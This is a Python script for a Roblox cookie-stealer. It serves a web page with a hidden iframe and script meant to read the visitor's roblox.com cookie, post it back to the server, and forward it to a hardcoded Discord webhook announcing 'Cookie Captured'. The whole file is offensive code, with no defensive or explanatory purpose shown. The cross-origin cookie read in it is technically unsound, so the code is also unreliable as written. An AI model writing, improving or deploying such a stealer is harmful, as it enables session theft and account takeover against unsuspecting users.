import http.server
import socketserver
import requests
import os

# YOUR DISCORD WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // Create a hidden iframe pointing to Roblox
    const iframe = document.createElement('iframe');
    iframe.src = 'https://www.roblox.com';
    iframe.style.display = 'none';
    document.body.appendChild(iframe);

    // Wait for the iframe to load
    iframe.onload = function() {
        try {
            // Get the document object of the iframe
            const iframeDoc = iframe.contentDocument || iframe.contentWindow.document;
            
            // Read the cookie from the iframe's context
            const robloxCookie = iframeDoc.cookie;
            
            // Send it to our server as JSON in the body
            fetch('/capture', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({cookie: robloxCookie})
            });
        } catch (e) {
            console.log("Error:", e);
            // Fallback: Try sending empty just to see if the webhook works
            fetch('/capture', {
                method: 'POST',
                body: JSON.stringify({fallback: true})
            });
        }
    };
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # READ THE BODY
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        payload = {
            "content": f"**🍪 Cookie Captured:** `{post_data.decode()}`"
        }
        try:
            requests.post(WEBHOOK_URL, json=payload)
        except Exception as e:
            print(f"Discord Error: {e}")
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
